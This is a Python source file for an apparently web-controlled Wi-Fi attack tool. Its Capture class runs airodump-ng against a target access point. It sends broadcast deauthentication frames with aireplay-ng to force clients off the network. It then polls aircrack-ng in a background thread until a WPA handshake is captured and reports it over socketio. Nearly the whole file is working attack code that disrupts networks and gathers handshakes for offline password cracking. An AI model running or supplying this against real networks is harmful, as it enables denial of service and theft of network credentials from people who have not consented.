import os
import re
import time
import subprocess
import threading


class Capture:
    def __init__(self, pm, socketio):
        self.pm = pm
        self.socketio = socketio
        self.handshake_found = False
        self.cap_file = None
        self._monitor_active = False

    def start(self, iface, bssid, channel, essid=''):
        self.handshake_found = False
        self._monitor_active = True

        safe = (essid or bssid.replace(':', '')).replace('/', '_').replace(' ', '_')
        self.cap_file = f'captures/{safe}'
        cap_path = self.cap_file + '-01.cap'

        cmd = [
            'airodump-ng',
            '-c', str(channel),
            '--bssid', bssid,
            '-w', self.cap_file,
            '--output-format', 'pcap',
            '--write-interval', '2',
            iface
        ]
        self.pm.run('capture', cmd)

        threading.Thread(
            target=self._watch_handshake,
            args=(cap_path, bssid),
            daemon=True
        ).start()

        return {'success': True, 'capfile': cap_path}

    def deauth(self, iface, bssid, client='FF:FF:FF:FF:FF:FF'):
        cmd = ['aireplay-ng', '--deauth', '10', '-a', bssid, '-c', client, iface]
        self.pm.run('deauth', cmd)
        return {'success': True}

    def stop(self):
        self._monitor_active = False
        self.pm.stop('capture')
        self.pm.stop('deauth')
        return {
            'success': True,
            'handshake_found': self.handshake_found,
            'capfile': (self.cap_file + '-01.cap') if self.cap_file else None
        }

    def _watch_handshake(self, cap_path, bssid):
        while self._monitor_active:
            time.sleep(3)
            if not os.path.exists(cap_path):
                continue
            try:
                r = subprocess.run(
                    ['aircrack-ng', cap_path],
                    capture_output=True, text=True, timeout=8
                )
                output = r.stdout + r.stderr
                if 'handshake' in output.lower() or (
                    bssid.upper() in output.upper() and 'WPA' in output
                ):
                    if not self.handshake_found:
                        self.handshake_found = True
                        self.socketio.emit('handshake_captured', {
                            'bssid': bssid,
                            'capfile': cap_path
                        })
            except Exception:
                pass
